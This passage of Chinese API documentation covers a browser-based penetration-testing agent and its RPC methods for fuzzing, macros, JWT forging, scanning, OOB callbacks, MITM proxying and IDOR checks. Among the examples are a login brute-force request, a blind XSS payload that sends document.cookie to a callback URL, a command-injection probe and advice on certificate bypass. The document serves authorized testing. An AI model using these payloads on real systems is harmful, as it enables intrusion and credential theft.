  返回体不直接带 `reqId`——双侧包已入册 packetList（`origin:"repeater"`），用各自 `fpLine` 中的 `req#N` 关联 `packetDetail` 取完整证据；`aSession==bSession` 报错、缺会话报错。**前置条件**：仅在 SRC 有登录授权、能拿到两个同权限账号时适用，无登录范围不应调用（走 blocked(需凭证) 出口）

## 模糊测试 / Intruder（载荷位 + 字典循环）

对标 Burp Intruder：在请求模板里用标记 `§` 标出载荷位，循环灌入字典发送，收集每条响应的状态码/长度/耗时/预览，用于暴力破解、参数遍历、边界 fuzz。

| 方法 | params | 说明 |
|---|---|---|
| `intruder.run` | 见下 | 循环发送，返回 `{ok,sent,mode,appliedDelayMs,probedWindowSec,results[],summary}`，每条 `{index,payload,status,length,timeMs,error,preview,bodyOmitted,bodyFullLen,previewTruncated}`——**三态在每条上，不在顶层**；`previewTruncated` 同时计入 300 字符硬截与 `previewMaxLen`，没取体时 `preview` 为空串且 `previewTruncated=false` |

**参数**
- `url` / `method` / `headers[]` / `body`：请求模板；其中出现标记 `§` 的位置会被替换为载荷。
- `marker`：标记符，默认 `§`。
- 载荷来源（三选一）：
  - `payloads`：`["a","b",...]` 字符串数组（sniper 模式，所有 `§` 替换为同一载荷）；
  - `lists`：`[["u1","u2"],["p1","p2"]]` 多列（配合 `mode`）；
  - `wordlistFile`：每行一个载荷的字典文件路径。
- `mode`：`sniper`（默认，所有标记取同一载荷）/ `pitchfork`（多列按行配对）/ `clusterbomb`（多列笛卡尔积）/ `batteringram`（同一载荷灌进所有标记位置）。
- 多列时可用位置标记 `§0§` `§1§` 指定取第几列；普通 `§` 取第 0 列。
- `payloadProcess`：可选载荷加工步骤数组 `[{op,value?}]`，按顺序对每个载荷生效；`op` 支持 `prefix` / `suffix` / `base64` / `base64url` / `url` / `hex` / `upper` / `lower` / `reverse` / `trim`。
- `payloadGen`：内置载荷生成器 `{type:"numbers|range|null",count,start,step,from,to}`，无需外部字典；与 `payloads` / `wordlistFile` 二选一。
- `delayMs`：每条之间延时（毫秒，限流防封号）；`concurrency`：并发数（默认 1，上限 32）；`maxResults`：最大发送数。
- `baselineStatus?` / `baselineLength?` / `onlyAnomalies?:bool` / `previewMaxLen?:int(默认120)` / `autoThrottle?:bool` / `throttleMarginMs?:int`：异常优先与智能限速开关。
> 示例（用户名+密码双列簇）：`intruder.run {"url":"https://x/login","method":"POST","body":"u=§0§&p=§1§","lists":[["admin","root"],["123","admin"]],"mode":"clusterbomb"}`。

## 宏 / 动态令牌关联（Macro）

录制/编排一段请求序列：从响应里提取动态值（CSRF / nonce / token / 会话），自动注入后续请求的 `{{var}}` 占位符。对标 Burp Session Handling / Macro 的"提取→重放"闭环，解决认证/CSRF/会话保持类测试的自动化（无需手工 session.export/import + browser.eval）。

| 方法 | params | 说明 |
|---|---|---|
| `macro.run` | `{"spec":{...}}` | 直接运行一段宏定义，返回 `{ok,vars,steps[]}`（每步含 status/length/timeMs/extracted）。只吃内联 `spec`——catalog 的「已存宏名则走 macro.runSaved」提示未实现，传 `{name}` 会 PARAM_MISSING，用 `macro.runSaved {name}`（known-issues #49） |
| `macro.save` | `{"name":"login","spec":{...}}` | 存为命名宏（可复用） |
| `macro.list` | `{}` | `{macros:[名字列表]}` |
| `macro.runSaved` | `{"name":"login","vars":{...},"iterations":1,"delayMs":0}` | 运行已存宏，可覆盖初始变量/轮次/延时 |
| `macro.remove` | `{"name":"login"}` | 删除命名宏 |

**spec 结构（宏是 HTTP 重放引擎，不是浏览器操作）**
```
{
  "vars": { "初始变量名": "初始值" },            // 可选：初始变量
  "iterations": 1,                              // 整段循环次数
  "delayMs": 0,                                // 每步默认延时（限速）
  "steps": [
    {
      "when": { "field":"status|body|<var名>", "op":"eq|ne|contains|exists|empty|gt|lt", "value":"..." }, // 可选条件分支
      "request": {                             // ① 重放一个 HTTP 请求（url 必填，其余可选）
        "url": "https://x/api/login",          // 支持 {{var}} 占位
        "method": "POST",
        "headers": [ { "name":"X-CSRF", "value":"{{csrf}}" } ],
        "body": "user=admin&token={{token}}"
      },
      "extractors": [                          // 跟随 request，从响应抽取写入 vars
        { "name":"csrf", "type":"regex", "source":"response", "pattern":"name=\"csrf\" value=\"(.*?)\"" },
        { "name":"token", "type":"json", "source":"response", "path":"data.token" },
        { "name":"loc", "type":"header", "source":"responseHeader:Location" }
      ],
      "elseRequest": { "url":"..." },          // when 不满足时用的请求（可选）
      "sign": {                                // ② 计算签名/令牌写入 vars
        "name": "sig", "type":"jwt", "alg":"hmacsha256",
        "secret":"{{secret}}", "message":"{{payload}}", "encoding":"hex"
      },
      "assert": {                              // ③ 断言，写入结果
        "field":"status", "op":"eq", "value":"200", "abortOnFail": false
      },
      "steps": [ ... ],                        // ④ 嵌套子步骤（when+steps 做分支）
      "else": [ ... ],                         // when 不满足时执行的嵌套步
      "delayMs": 0                             // 单步覆盖延时
    }
  ]
}
```
- `{{var}}` 可出现在 url / method / 请求头 / 请求体，运行时被替换为 vars 当前值。
- 每步的**执行体**必须是 `request` / `sign` / `assert` / `steps`（嵌套）之一；`extractors` 跟随 `request` 抽取。
- `extractors[].source`：`response`（默认）/ `request` / `cookie`（=Set-Cookie）/ `responseHeader:<Name>` / `requestHeader:<Name>`；`type`：`regex`（取首个捕获组）/ `json`（按 `path`）/ `header`（整段原值）。
- 校验器在运行前静态检查：每步必须含 `request`/`sign`/`assert`/`steps` 之一，且 `request` 需 `url`、`sign` 需 `name`、`assert` 需 `field`，否则 `macro.run` 直接报错（这正是旧文档写 `action` 会被拒的根因）。
- 典型链："登录拿 token → `extractors` 抽 token → 带 token 访问 → `assert` 校验响应 → `iterations>1` 循环探测 token 是否变化/失效"。

> 应用级脚本（#13）即 **宏**：`macro.save` 存一段 RPC 序列，可 `macro.runSaved` 反复执行，也可被 `session.autoReauth` 触发——无需多轮手工往返。

## 序列编排（sequence.run）

一次 RPC 跑多步编排，替代多轮手工往返（认证→取 token→带 token 请求→断言）。

| 方法 | params | 说明 |
|---|---|---|
| `sequence.run` | `{"steps":[...],"stopOnError":true}` | `steps` 每步 `{type:"browser.eval"\|"browser.navigate"\|"wait", ...}`，type 白名单（**禁止嵌套 sequence.run**）、≤50 步；步骤间：`capture:"$.token"` 从 eval 结果抽变量（eval 结果包装在 `result` 字段，JSONPath 未命中自动降级 `$.result.token`），后续步骤字符串用 `${var}` 插值；步骤失败=执行异常/`ok:false`/`error` 非空/capture 未命中；`stopOnError:false`=失败后继续。返回 `{ok,steps,executed,stoppedAt,failedStep,failedError,failedCode,stepResults[],captured,finalDiff:null(预留)}`。`failedCode`=第一个失败步骤的业务码（如 `STATE`/`TAB_NOT_FOUND`，与外层错误信封 `code` 同源）；`stepResults[]` 中失败步骤 entry 同带 `code` 键；非 RpcException 失败（如参数/JSON 错）`code` 键省略、`failedCode` 为 null |

- 典型链：`sequence.run {steps:[{type:"browser.navigate",url:"/login"},{type:"browser.eval",script:"...login...return {t:csrf}",capture:"$.t"},{type:"browser.eval",script:"fetch(...${t})..."}]}`——登录→抽 CSRF→带 CSRF 请求一趟完成。
- 失败语义明确：返回里 `stoppedAt`/`failedStep`/`failedError` 直接定位断点，不是"只回成功了的前半段"。`failedCode` 与失败步骤 entry 的 `code`（2026-10 第五轮 U3 起）进一步给出业务码，可程序化分流（`STATE`=改状态重试、`TAB_NOT_FOUND`=换标签 id）而不用解析中文 error 文本。

## 编解码 Codec（Base64 / URL / Hex / JWT）

| 方法 | params | 说明 |
|---|---|---|
| `codec.encode` | `{"op":"base64\|url\|hex\|jwt","text":"...", ...}` | 编码。`jwt` 需 `payload`（JSON 串），可选 `header`（JSON 串）、`secret`（HS256 签名，省略则 alg=none 空签名）、`alg`。返回 `{ok,op,result}` 或 `{ok,op,token}` |
| `codec.decode` | `{"op":"base64\|url\|hex\|jwt","text":"..."}` | 解码。`jwt` 返回 `{ok,op,header,payload,signature,raw}`（签名不校验，仅拆出三段） |
| `codec.decodeCaptured` | `{"id":N,"part":"request\|response","op":"auto\|text\|base64\|url\|hex\|jwt","maxBytes":200000}` | 从**已抓包**取体，先按 `Content-Encoding`/字节魔数解压（gzip/zlib/deflate/br）再解码；`auto` 自动识别 JWT/hex/base64/url，返回 `{ok,packetId,part,op,rawLength,truncated,decodeError,result,hint}` |
| `codec.process` | `{"text":"...","steps":[{"op":"base64-decode"},{"op":"url-decode"}]}` | 多步链式编解码（Burp Decoder 风格）；op 支持 `base64/url/hex/html` 的 `encode`/`decode`、`base64url-encode/decode`、`rot13`；返回 `{ok,steps,result,length}` |
| `codec.jwt.verify` | `{"token":"...","secret":"可选HS256密钥"}` | 解析 header/payload 并校验 HMAC 签名；`alg=none` 判不安全；返回 `{valid,alg,header,payload,signaturePresent,error}` |

> 常用：把抓到的 token 用 `codec.decode {"op":"jwt"}` 看载荷；改 `alg`/`payload` 后用 `codec.encode {"op":"jwt","secret":"..."}` 重新签出测试令牌（none-alg / 弱密钥 / 密钥混淆等 JWT 攻击）；对参数做 Base64/URL/Hex 变形 fuzz。

## 被动扫描（scan）

| 方法 | params | 说明 |
|---|---|---|
| `scan.passive` | `{"afterId":0,"limit":500,"sessionId":"可选","minSeverity":"info\|low\|medium\|high"}` | 只读已抓流量，不发新请求、不改证据。检查安全响应头、Cookie 属性、CORS 配置、敏感信息、查询参数反射等，返回 `{ok,scanned,findingCount,truncated,minSeverity,findings[]}`；每条 finding 带 `packetId/severity/category/name/evidence/hint/url/method`，`id` 形如 `PS-<packetId>-<category>`。

> `findings` 是**线索**而非最终漏洞判定；`minSeverity` 默认 info，实战常用 medium 过滤噪声。连续抓包后按 `afterId` 增量扫描，避免重复上报旧包。

| 方法 | params | 说明 |
|---|---|---|
| `scan.active` | `{"url":"含§的URL","method":"GET","body":"含§","headers":[],"payloads":[],"checks":[],"delayMs":0,"maxRequests":12,"useBrowserSession":false}` | 受限主动探测：先发基线，再逐个注入无害探针（`SECBREFLECT9`/SQLi 特征串/`; echo SECBCMD` 等），按响应差异给信号。返回 `{ok,sent,checked,baseline,findingCount,findings[],hint}`，每条 finding 带 `category/severity/payload/status/length/timeMs/reqId/evidence/hint`。`checks` 可选 `reflection/cmd/sqli/xss/traversal/ssrf/crlf/oob/redirect/host/status/length/timing`，缺省全开；`oobToken` 可与 `oob.*` 联动查带外回显；`maxRequests` 含基线，2..50。 |

> `scan.active` 不是通用扫描器：只覆盖反射回显、命令回显、数据库错误特征、HTML 标签回显、路径穿越特征、SSRF 标记回显与状态码/长度/耗时差异这几类信号，且仅用于授权目标；所有发出去的包都进 `packetList`（`origin:"repeater"`），可用 `evidence.export` 取证。

| 方法 | params | 说明 |
|---|---|---|
| `scan.sequencer` | `{"tokens":["..."],"header":"Set-Cookie","afterId":0,"sessionId":"","minSamples":10}` | 令牌随机性启发式分析。传 `tokens` 或省略后从抓包 `Set-Cookie` 提取；返回唯一率、相邻重复、字符熵、长度分布与 `verdict`（weak/moderate/strong）。仅为线索，不是密码学强度证明 |
| `scan.sitemap` | `{"afterId":0,"sessionId":"","host":"","limit":1000}` | 从抓包构建站点地图：按 host / method / 模板化路径聚合，返回状态码集合、MIME、首末 reqId 与 `interesting` 标记；只读不发请求 |
| `scan.crawl` | `{"startUrl":"http(s)://...","maxPages":30,"maxDepth":3,"allowedHosts":[],"includeExternal":false,"includeSitemap":true,"delayMs":0}` | 受限 BFS 爬虫：从 HTML 抽链接/表单/脚本地址，按 host 与深度约束展开；请求经 `repeater.send` 入册，返回 `{pages,visited,discovered,skipped}` |
| `scan.authMatrix` | `{"endpoints":["..."],"roles":[{"name":"alice","session":"alice"},{"name":"bob","session":"bob"}],"method":"GET"}` | 角色越权矩阵：每个端点用各角色会话发请求，以第一角色为基线，标记 bypass/status_mismatch/body_diff 线索 |
| `packet.diffText` | `{"a":N,"b":N,"part":"response","maxLines":500}` | 两包响应/请求体的行级 LCS diff，返回 `added`/`removed` 与前 200 条 `changes`（`op` 为 `+`/`-`） |
| `project.export` | `{"limit":2000,"path":"可选"}` | 导出会话台账 JSON（version/session/packets，只含 id/哈希/状态/指纹，不含响应体）；可落盘 |
| `project.import` | `{"json":"...","path":"可选"}` | 回导归档台账；重复 reqId 跳过；只含台账字段、不含响应体 |

### 发现台账与 Organizer（finding / organizer）

| 方法 | params | 说明 |
|---|---|---|
| `finding.add` | `{"title":"...","severity":"medium","category":"","url":"","evidence":"","hint":"","source":"manual"}` | 新建一条发现 |
| `finding.import` | `{"findings":[...]}` | 从扫描结果批量导入（自动映射 name/category/severity/evidence） |
| `finding.list` | `{"status":"","severity":""}` | 按状态/严重度过滤列出 |
| `finding.get` | `{"id":N}` | 取单条详情 |
| `finding.update` | `{"id":N,"status":"confirmed","note":"..."}` | 改状态（new/confirmed/ignored/fixed）与备注 |
| `finding.remove` | `{"id":N}` | 删除发现 |
| `finding.clear` | `{}` | 清空发现台账 |
| `organizer.save` | `{"reqId":N,"label":"","note":"","url":"","method":""}` | 收藏一个请求（按 packetList 的 reqId） |
| `organizer.list` | `{}` | 列出收藏的请求 |
| `organizer.remove` | `{"id":N}` | 删除收藏项 |
| `rpc.export` | `{"category":"可选","path":"可选"}` | 从 MethodCatalog 导出机器可读契约（方法名/参数/返回/别名/类别），供外部脚本或 AI 接入 |
| `evidence.timeline` | `{"afterId":0,"sessionId":"","limit":500}` | 按时间排序的会话事件流（reqId/time/method/url/status/ms/origin） |
| `evidence.compareSessions` | `{"sessionA":"...","sessionB":"..."}` | 两会话的请求量/主机/状态码分布对比，并列出各自独有端点 |

## WebSocket 捕获分析

CEF/CefSharp **不支持改写或挂起 WS 帧**（无原生 API），因此本能力为**观察/分析**级：通过 DevTools Network 域捕获 WS 连接的建连、收/发帧（含 opcode、mask、payload）。

| 方法 | params | 说明 |
|---|---|---|
| `ws.enable` | `{"tabId":"可选标签id"}` | 订阅 WS 帧捕获（须在建连**前**开启）；`tabId` 只订阅该标签，不传则订阅当前全部标签 |
| `ws.list` | `{}` | `{connections[]}`：每条含 `requestId/tabId/url/createdAt/closedAt/sent/received` |
| `ws.frames` | `{"requestId":"..."}` | 该连接全部帧 `{ts,dir( sent\|received),opcode,masked,payload}` |
| `ws.clear` | `{}` | 清空已捕获连接 |

> 多标签：调用 `ws.enable` 会订阅当时全部标签；新开标签后再 `ws.enable` 即可覆盖。改/拦截 WS 帧超出 CEF 能力，需用外部代理（见下节）做 MITM。
> **一键桥接（要真正改 WS 帧时）**：`SecBrowser-Agent.exe --proxy 127.0.0.1:8080` 启动，另开 `mitmproxy -p 8080 --listen-host 127.0.0.1`（或 Burp 监听 8080）。链路：`SecBrowser-Agent --proxy :8080` → `mitmproxy -p 8080` → 上游。WS 建连与收/发帧在代理里可见可改；`ws.*` 仍负责浏览器侧观察对照。这是 CEF 限制下唯一可行路径（注意：运行时 `proxy.set` 是尽力而为，可靠方式始终是启动参数 `--proxy`）。

## 外带 / OOB（盲 SSRF、盲 XSS、SSRF 回调）

盲注类漏洞需要**可回调的接收端**。两种方式：

1. **本地 Webhook 模拟器（首选，无需公网）**：本应用内置 `webhook.start` 起一个本地 HTTP 接收端（默认 `http://127.0.0.1:8891/oob`，端口可配）。在目标可回连到你本机的授权场景（如内网靶机、同机 pikachu），直接把 `webhook` 给的 URL 拼进 payload：
   - 盲 SSRF：`repeater.send {"url":"http://<target>/fetch?u=http://127.0.0.1:8891/oob"}` → `webhook.list` 看是否收到回调，即证 SSRF 可达。
   - 盲 XSS：`<svg onload=fetch('http://127.0.0.1:8891/oob?'+document.cookie)>` → `webhook.list` 命中即证明。
   - 工作流：`webhook.start {"port":8891}` → 发 payload → `webhook.list` 查 hit（`{method,path,query,headers,body}`）→ `webhook.clear` 复位。
2. **公网 Collaborator**：目标无法回连你本机时用你自己的 Collaborator / `interact.sh` / `canarytokens` / 自建公网 `http://<your-host>/oob`；把外带域名拼进 payload（如 `<svg onload=fetch('//<id>.oastify.com')>`），到回调平台看 DNS/HTTP 命中。
> 两条路都需 `codec.encode` 对 payload 做变形绕过过滤；回调域名必须是你控制的资产，目标需在你授权范围内。能走本地 webhook 就不要暴露公网。

## 越权 IDOR/BOLA 扩展到 N 角色

| 方法 | params | 说明 |
|---|---|---|
| `idr.compare` | `{"requests":[{url,method,headers,body}, ...]}`（≥2）或 `{"requestA":{...},"requestB":{...}}` + `{"ignorePatterns":[regex...]}` | 同 `requestA`/`requestB` 等价，但支持 N 个请求，逐项与 `requests[0]` 做 Diff，返回 `baseRole` + `roles[]`。**去噪裁决**：每角色/顶层增 `denoisedDiff`（内置 ISO 时间戳/日期/UUID/epoch 毫秒/nonce·random·traceId·requestId 字段 + `ignorePatterns` 掩码成 `<noise>` 后的 diff）、`sameAfterDenoise`、`verdict:"safe\|violated\|inconclusive"`、`denoisePatternsApplied`（实际生效规则）；（续见本节末尾条目） |
| `idr.matrix` | `{"url","method","headers":[],"body","sessions":["A","B","C"],"ignorePatterns":[...]}` | 多权限矩阵越权：用 `session.save` 存的命名会话逐一注入 Cookie，打同一端点，与 base（sessions[0]）做 Diff，返回 `roles[]`（每角色 `status`/Diff）。**去噪裁决**：每角色增 `denoisedDiff/sameAfterDenoise/verdict`，顶层增 `sameAfterDenoise`/`verdict`（取各角色最坏）/`denoisePatternsApplied`；覆盖"普通/管理/审计"等多角色权限矩阵 |

> 用法：账号 A/B/C 分别登录后 `session.save A/B/C`，再 `idr.matrix {"url":"/api/order/1","sessions":["A","B","C"]}` 一次看出谁越权。

### 上表方法说明（长文，按需阅读）

- `idr.compare` —— verdict=safe（去噪后相同且状态码一致）/violated（有实质差异且状态码不同或长度差>max(32,10%)）/inconclusive（需人工）；`ignorePatterns` 与 `diff.autoBaseline` 同参数名、同解析（非法正则报错）

## 限流自动探测

| 方法 | params | 说明 |
|---|---|---|
| `ratelimit.probe` | `{"url","method","headers":[],"body","count":20,"concurrency":5,"delayMs":0,"autoFeed":true}` | 爆发式发送 `count` 次，返回 `{ok,total,statusCounts,rateLimited,limitedCount,firstLimitedIndex,retryAfters[],windowGuessSec,autoFeed,fed,fedHost,fedWindowSec}`：自动识别 429/403、收取 `Retry-After`、按首末限流点估算滑动窗口秒数，无需肉眼看；（续见本节末尾条目） |

### 上表方法说明（长文，按需阅读）

- `ratelimit.probe` —— **`autoFeed`（默认 true）**：探测到限流后自动启用全局退避并把窗口写入 perHostState（`fed:true`/`fedHost`/`fedWindowSec` 回显，`agent.status.throttle.probeWindows` 可见），后续 `repeater.send`/`browser.navigate` 直接享受自动退避——**无需手工 `agent.setThrottle`**；`autoFeed:false` 保持旧纯探测行为

## 业务不变量断言

| 方法 | params | 说明 |
|---|---|---|
| `assert.check` | `{"actual":"...","expect":"...","op":"eq\|ne\|contains\|exists\|empty\|gt\|lt"}` | 一次性断言，返回 `{ok,pass,actual,expected,op}`。工作流内不变量校验用宏 `assert` 步骤（见「宏」章节）：如"删除后余额应不变" |

## Webhook 回调模拟器

本地 HTTP 接收端，模拟/接收异步回调（webhook、OAuth 重定向、SSRF/盲 XSS 回连等），把回调 URL 交给目标即可。

| 方法 | params | 说明 |
|---|---|---|
| `webhook.start` | `{"port":8891}` | 在 `http://127.0.0.1:<port>/` 监听，返回 `{ok,url,port}`（权限不足会提示 `netsh http add urlacl`） |
| `webhook.stop` | `{}` | 停止监听 |
| `webhook.list` | `{}` | `{callbacks:[{id,method,path,query,remoteIp,headers,body,timestamp}]}` |
| `webhook.clear` | `{}` | 清空已收回调 |

> 回调 URL 须能被目标回连本机（同网/公网，或配合 `--proxy`）；纯盲 OOB 仍建议用 Collaborator 等外部服务（见上节）。

### 本地 OOB 回调模拟（oob）

> 复用 webhook 接收器，为每次探测生成唯一 token URL，按 token 过滤命中；只覆盖能回连本机的 HTTP 回调。

| 方法 | params | 说明 |
|---|---|---|
| `oob.endpoint` | `{"port":8891}` | 生成 `{token,url}`，例如 `http://127.0.0.1:8891/oob/oob-xxxx` |
| `oob.check` | `{"token":"..."}` | 返回 `{count,hits[]}`，每条含 method/path/query/remoteIp/headers/body/timestamp |
| `oob.payload` | `{"token":"...","kind":"http\|img\|script\|url"}` | 生成嵌入回调 URL 的现成 payload 字符串 |
| `oob.clear` | `{"token":"..."}` | 清除命中（共享接收器，会清掉所有 token 的命中） |

**外部 Collaborator 客户端**（应用只生成与轮询，不托管公网服务）：

| 方法 | params | 说明 |
|---|---|---|
| `oob.remote.set` | `{"baseUrl":"https://collab.example","apiKey":"可选"}` | 保存外部服务根地址，设置时**不发请求** |
| `oob.remote.status` | `{}` | `{configured,baseUrl,hasApiKey}` |
| `oob.remote.endpoint` | `{}` | 生成 token、HTTP URL、DNS 名称与现成 payload（URL/img/script/nslookup） |
| `oob.remote.poll` | `{"token":"..."}` | `GET {baseUrl}/poll?token=...&key=...`；服务不可达回 `ok:false,code:POLL_FAILED` |
| `oob.remote.payload` | `{"token":"...","protocol":"http\|dns\|smtp\|header\|xss\|ssrf"}` | 按协议生成带 token 的 payload 文本（DNS 查询、mailto、HTTP 头、XSS/SSRF 串） |

## 上游代理链式转发 + TLS

把浏览器流量导给外部 Burp/Caido 做组合测试。

- **可靠方式（推荐）**：启动时加参数 `--proxy host:port`，例 `SecBrowser-Agent.exe --proxy 127.0.0.1:8080`。CEF 在初始化时设置 `--proxy-server`，所有流量（localhost 除外）走上游代理。已实测：代理日志可见 `CONNECT example.com:443`，链路打通。
- **运行时（best-effort）**：`proxy.set` `{"host","port","scheme":"http","ignoreCertErrors":false}` / `proxy.clear` / `proxy.status`。注意 CEF 运行时 `SetPreference("proxy")` 对**已创建**的浏览器上下文常不生效，新标签也不一定能继承——生产链路请以 `--proxy` 启动参数为准。
- **TLS MITM 证书**：上游代理（如 Burp）用自己的自签 CA 做 HTTPS MITM 时，浏览器会报证书错误。调 `cert.setIgnoreErrors` `{"enabled":true}` 让请求处理器忽略证书错误（RequestHandler.OnCertificateError 返回继续），从而允许被代理解密。默认关闭，按需开启。
> 典型组合：以 `--proxy 127.0.0.1:8080` 启动 → `cert.setIgnoreErrors {"enabled":true}` → 外部 Burp 里看/改全部流量；WS 帧层面观察用 `ws.*`。

## 内置 MITM 代理（mitm）

> 进程内 HTTP/HTTPS 正向代理，让任意支持代理设置的客户端流量经过 SecBrowser；第一阶段提供启动/停止/证书信任与状态，拦截与改包能力随后接入。依赖 `Titanium.Web.Proxy` 3.2.3（MIT，net8.0），已随自包含发布一起交付。

| 方法 | params | 说明 |
|---|---|---|
| `mitm.start` | `{"port":8899,"decryptSsl":true}` | 在 127.0.0.1 启动代理；`decryptSsl:true` 会生成根证书但不**自动信任**，`false` 仅 CONNECT 透传。返回 `{ok,state,port,decryptSsl,hint}`，重复启动回 `ALREADY_RUNNING` |
| `mitm.stop` | `{}` | 停止并释放代理 |
| `mitm.status` | `{}` | `{ok,state,running,port,decryptSsl,interceptEnabled,held,requests,error}` |
| `mitm.cert.trust` | `{"machine":false}` | 把根证书装进当前用户（`machine:true` 为本机，需管理员）。须先 `mitm.start`；未信任时客户端访问 HTTPS 会报证书错误 |
| `mitm.cert.status` | `{}` | 查看根证书 subject / issuer / 指纹 / 有效期 |
| `mitm.cert.regenerate` | `{}` | 重新生成根证书；旧信任需重装 |
| `mitm.cert.export` | `{}` | 导出公钥证书 PEM（不含私钥） |
| `mitm.cert.verifyTrust` | `{}` | 检查当前用户 Root 存储是否信任该证书 |
| `mitm.intercept.setEnabled` | `{"enabled":true}` | 开启后每个经代理的请求被挂起，直到 `forward`/`drop`；关闭时自动放行全部挂起请求 |
| `mitm.intercept.list` | `{}` | `{ok,enabled,held,items:[{id,method,url,heldAt}]}` |
| `mitm.intercept.get` | `{"id":N}` | 取单条挂起请求详情（含 `body`） |
| `mitm.intercept.forward` | `{"id":N,"url":"改写URL?","body":"改写请求体?"}` | 放行；可选改写目标 URL 与请求体 |
| `mitm.intercept.drop` | `{"id":N}` | 丢弃请求，给客户端返回空响应 |
| `mitm.rule.add` | `{"scope":"request\|response","target":"url\|body\|header","name":"头名(target=header)","find":"...","replace":"...","isRegex":false,"caseSensitive":false}` | 自动 Match & Replace：对经代理的流量按添加顺序改写；无需开 intercept |
| `mitm.rule.list` | `{}` | 查看全部规则 |
| `mitm.rule.remove` | `{"id":N}` | 删除指定规则 |
| `mitm.rule.clear` | `{}` | 清空全部规则 |

> 安全口径：代理**只监听 loopback**，不修改系统代理设置；根证书生成与信任分离，必须由调用方显式执行 `mitm.cert.trust`。不要把生成的根证书私钥（pfx）分发给他人。

> **启动参数 `--mitm [--mitm-port 8899]`**：在 CEF 初始化前自动拉起内置代理，并把 `CefHost.UpstreamProxy` 指向它——浏览器自身流量也会经过 MITM。该模式会自动放行自签证书（`IgnoreCertErrors=true`），因为根证书默认不信任；如需真实信任链，先 `mitm.cert.trust` 再关闭该开关。与 `--proxy` 同时出现时以 `--mitm` 为准。

## 越权 IDOR/BOLA 助手

> 方法 `idr.compare` 的完整签名（含 N-role 扩展 `requests[]`、去噪裁决 `denoisedDiff`/`verdict`、可选 `ignorePatterns`）见上文「越权 IDOR/BOLA 扩展到 N 角色」节。本助手节仅补实战用法，不重复方法表：

- 两个请求规格同 `repeater.send`；`cookie` 字段便捷设置 Cookie 头，配合 `cookie.import`/`session.import` 注入 A、B 两账号会话后对比。
- **裁决口径**：`verdict=safe`=去噪后无实质差异且状态码一致；`violated`=有实质差异且（状态码不同或长度差>max(32, 10% 长)）；`inconclusive`=有差异但未触发上述条件（人工复核）。先看 `verdict` 再决定要不要翻 `denoisedDiff`。

## 会话处理 / 自动重认证

| 方法 | params | 说明 |
|---|---|---|
| `session.autoReauth` | `{"probe":{url,method,...},"expiryStatus":401,"expiryBodyContains":"login","macro":"authName" 或 "macroSpec":{...}}` | 先发探针请求；若命中期条件（状态码匹配 / 响应体含关键字）则自动运行指定宏重新认证，返回 `{ok,expired,probeStatus,reauth}`。等价于 Burp Session Handling Rules 的"过期自动重认证" |

> 应用级脚本（#13）即 **宏**：`macro.save` 存一段 RPC 序列，可 `macro.runSaved` 反复执行，也可被 `session.autoReauth` 触发——无需多轮手工往返。

## 网站源码

| 方法 | params | 返回 |
|---|---|---|
| `source.tree` | `{}` | 站点源码目录树（host→目录→文件） |
| `source.readFile` | `{"path":"127.0.0.1/pikachu/index.php"}` 或 `{"path":"...","start":1,"end":3}` | `{path,content}`；未找到会提示先 navigate；带 `start/end` 时只回该行段并返回 `{start,end,totalLines,truncated}` |
| `source.search` | `{"keyword":"password"}` | `{keyword,count,results[]}`，每条含 path/index/line/snippet |
| `source.searchInFile` | `{"path":"...","keyword":"password"}` | `{path,keyword,count,results[]}`，每条含 index/line/snippet |

| `source.extract` | `{"path":"127.0.0.1/pikachu/index.php","keyword":"select"}` | 从源码文件按关键词抽行：`{path,keyword,count,results[]}`，每条含 index/line/snippet；只回命中行，不回全文 |

注意：path 统一用 `host/路径` 格式（如 `127.0.0.1/pikachu/index.php`），`source.search`/`searchInFile` 返回的 path 可直接传给 `readFile`。源码内容来自**捕获的 HTTP 响应体**（浏览器实际收到内容），服务端代码（如 PHP）只有出现在响应里才能搜到。要整文件全文用 `source.readFile`，只要命中行用 `source.extract`。

## 侦察 / 技术栈指纹（recon）

基于**已捕获会话数据**（响应头 / Cookie / 源码树 `source.tree` / 请求 URL）做技术栈指纹识别，**不主动发任何新请求**（零额外 token、不触达目标）。

| 方法 | params | 返回 |
|---|---|---|
| `recon.fingerprint` | `{"host":"127.0.0.1（可选，可带端口或 http://；缺省取当前会话）","deepScan":false,"tabId":"可选标签id"}` | 技术栈结构化信号（见下），含 `evidenceCount` / `savedBytes`；`tabId` 基于该标签捕获做指纹（不传=当前会话） |
| `agent.reconSummary` | `{"includeStorage":false,"includeRecentPackets":0}` | 会话概览：`status`/`cookies`/`session` 布尔/`tabs`/`storageKeys`/`recentPackets`（详见 O6） |

`recon.fingerprint` 返回字段（均为数组，元素 `{type,name,version?,evidence,description?,confidence}`；`versionHints` 额外带 `version`）：
- `server`（Web 服务器，如 Apache/Nginx/IIS）+ 版本
- `component`（服务器组件，如 OpenSSL/mod_fcgid）
- `technology`（语言/运行时，如 PHP/Java/Python/Node.js）+ 版本
- `framework`（框架，如 Spring/ASP.NET/Express/JFinal）
- `security`（安全特性/防护，如 HSTS/安全狗/Janusec）
- `os`（操作系统，如 Windows/Ubuntu）
- `panel`（主机面板，如 Plesk）
- `cdn`（CDN，如 Cloudflare）
- `builder`（建站程序，如 Weebly）
- `analytics`（统计/追踪，如 Google Analytics/Baidu/Matomo）
- `cms`（CMS，如 WordPress/Discuz!，匹配 `<meta name=generator>` 等）+ 版本
- `jsLibs`（前端 JS 库，如 jQuery/Vue/React/Bootstrap，匹配 `source.tree` 文件名或源码内容）+ 版本
- `versionHints`（版本线索汇总）
- `waf`（WAF，如 Cloudflare/阿里云盾/安全狗/腾讯云 WAF）
- `evidenceCount`（命中总证据条数）、`savedBytes`（恒为 0，本方法不读取响应体）

规则来源：移植 SnowEyes 的 `HEADERS`(41)/`COOKIES`(3)/`ANALYTICS`(3)，并扩展 CMS、JS 库、WAF 三类（SnowEyes 缺失）。**只产出结构化信号，不含 CVE / 漏洞判定**。

> `version` 字段可能为空（`null`）：表示已检测到该技术/库，但已捕获数据里没有版本令牌。这属于"已检测无版本"，**不要**据此认为未检测。带版本的文件名（如 `jquery-2.1.4.min.js`）或含版本特征的源码会回填版本。WAF 仅基于**响应头 + WAF 专属 cookie** 判定，不扫整页正文/JS，无-WAF 服务器（如本地纯 Apache）不会误报。字体/UI 框架（Font Awesome、Google Font API 等）同样纳入 `jsLibs`/`cdn` 检测。

前置条件：需先 `browser.navigate` 目标并完成一次捕获（该 host 的 `source.tree` 或抓包非空）。否则：
- 未传 `host` 且当前无已捕获会话 → `PARAM_MISSING`（hint：传入 `host` 或先 navigate）
